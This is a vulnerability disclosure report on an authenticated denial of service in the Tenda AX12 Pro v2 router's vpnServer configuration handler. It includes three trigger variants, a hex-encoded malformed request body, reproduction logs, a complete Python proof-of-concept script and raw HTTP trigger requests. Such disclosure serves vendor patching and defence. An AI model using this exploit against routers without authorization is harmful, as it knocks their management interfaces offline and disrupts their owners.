# Tenda AX12 Pro v2 - Denial of Service via Improper Input Validation in setModules (vpnServer)

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=vpnServer

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the vpnServer configuration module. Insufficient validation of malformed request body input or oversized values supplied to the vpnServer.startIP or vpnServer.endIP parameters in setModules requests disrupts the HTTP management service. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger form | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | Malformed raw JSON body in `POST /;stok=<token>/goform/setModules?modules=vpnServer` | Recorded bodies of 2544, 281, and 458 bytes; canonical 281-byte body (473-byte UTF-8 logical body) reproduced 3/3 | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |
| 2 | Oversized `vpnServer.endIP` value | 11049 literal `A` characters (canonical, reproduced 3/3); 10040-character oversized string; `aa`, `haha`, and `65543` returned normal HTTP 200 | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |
| 3 | Oversized `vpnServer.startIP` value | `10.0.0.100` repeated 19 times (190 characters, canonical, reproduced 3/3); 4096 `A` characters; two 20007-character oversized strings; `10.0.0.100` repeated 7 times (70 characters) returned normal HTTP 200 | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. Malformed bodies were sent as raw JSON bytes without reserialization; the firmware request wrapper converts the Latin-1-decoded string to UTF-8, producing 473 bytes from the 281-byte recorded body. Named-field variants changed only the specified field; `vpnServer.mppeEn` did not reproduce.

**Screenshot evidence map:** Variant 1 (malformed `vpnServer` body) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_browser_case1.png](images/04_device_state_browser_case1.png). Variant 2 (oversized `vpnServer.endIP`) → [05_poc_terminal_case2.png](images/05_poc_terminal_case2.png), [06_device_state_browser_case2.png](images/06_device_state_browser_case2.png). Variant 3 (oversized `vpnServer.startIP`) → [07_poc_terminal_case3.png](images/07_poc_terminal_case3.png), [08_device_state_browser_case3.png](images/08_device_state_browser_case3.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. For the representative PoC, send `setModules?modules=vpnServer` with `vpnServer.startIP` set to `10.0.0.100` repeated 19 times (see MSG and PoC).
3. Observe that the connection closes without an HTTP response and that subsequent management requests fail or are temporarily unavailable.
4. For Variant 1, send the malformed logical body below; Variant 2 uses `vpnServer.endIP` with 11049 `A` characters.
5. Power-cycle the router to restore a known-good state.

**Variant 1 malformed body (281 recorded bytes, 473 UTF-8 bytes)**
```text
7b2276706e536572766572223a7b22736572766572456e223a747275652c2273746172744950223a2231302e302e302e313030222c226d707065456e223a66616c73652c22656e644950223a22f08081a7e080abfe8080808081a7f0808186fe8080808081a5c1a9c1a95c4703f08080aaf880808186f8808081affe8080808080b4f88080818fe08183fe8080808080aef8808081acf8808080a9fe808080808199e0818e3a41e081affc80808080b4fc80808081a0e0819473e080acf880808182c1acf080818efe808080808181e080b9fc80808080aee08193f08080b95a58fc808080819fe08184c1a5c0a9f8808081a7fe808080808189c18fe0819ac19550fe8080808080bee081a7fc80808080a0c182c0ba227d7d
```

**Verification and controls**
- Variant 1: all three retained malformed bodies (2544, 281, and 458 bytes) matched the outage; the 281-byte canonical body reproduced in 3/3 controlled runs.
- Variant 2: `aa`, `haha`, and `65543` returned normal HTTP 200; 10040-character and 11049-character values matched the outage; the 11049 `A` canonical value reproduced in 3/3 controlled runs.
- Variant 3: `10.0.0.100` repeated 7 times (70 characters) returned normal HTTP 200; the 190-character repeated value, 4096 `A`, and two 20007-character values matched the outage; the 190-character canonical value reproduced in 3/3 controlled runs.
- Attribution: each named-field value changed only the target parameter; malformed bodies were sent as recorded without other modifications. `vpnServer.mppeEn` did not reproduce. Baseline requests returned normal HTTP responses and health checks; a power cycle restored service after every run.

**Manual reproduction evidence**

The captures and output excerpts below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Malformed `vpnServer` body**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=vpnServer with a malformed raw JSON body (281 bytes) (473 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for malformed vpnServer body](images/03_poc_terminal_case1.png)

*Manual PoC terminal output for Variant 1: the 281-byte malformed body (473 UTF-8 bytes) ends with `ConnectionError` after 0.01 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error after the malformed vpnServer body](images/04_device_state_browser_case1.png)

*Browser capture during the outage after Variant 1 shows `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

**Variant 2 — Oversized `vpnServer.endIP`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=vpnServer with an oversized vpnServer.endIP value (11049 characters) (11129 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized vpnServer.endIP](images/05_poc_terminal_case2.png)

*Manual PoC terminal output for Variant 2: the 11049-character `vpnServer.endIP` request (11129 UTF-8 bytes) ends with `ConnectionError` after 0.01 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error after the oversized vpnServer.endIP value](images/06_device_state_browser_case2.png)

*Browser capture during the outage after Variant 2 shows `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

**Variant 3 — Oversized `vpnServer.startIP`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=vpnServer with an oversized vpnServer.startIP value (190 characters) (270 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized vpnServer.startIP](images/07_poc_terminal_case3.png)

*Manual PoC terminal output for Variant 3: the 190-character `vpnServer.startIP` request (270 UTF-8 bytes) ends with `ConnectionError` after 0.01 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error after the oversized vpnServer.startIP value](images/08_device_state_browser_case3.png)

*Browser capture during the outage after Variant 3 shows `ERR_CONNECTION_REFUSED`; the private target address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 vpnServer.startIP denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
TRIGGER_VALUE = "10.0.0.100" * 19  # 190 characters
TRIGGER_BODY = json.dumps({"vpnServer": {"serverEn": True, "startIP": TRIGGER_VALUE, "mppeEn": False, "endIP": "10.0.0.200"}}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=vpnServer"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=vpnServer with oversized vpnServer.startIP ({len(TRIGGER_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=vpnServer HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 375
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains `10.0.0.100` repeated 19 times (190 characters) in `vpnServer.startIP` (270 UTF-8 bytes):
```json
{"vpnServer":{"serverEn":true,"startIP":"<10.0.0.100 repeated 19 times (190 characters)>","mppeEn":false,"endIP":"10.0.0.200"}}
```

### Credit

```text
CRFuzzer
```
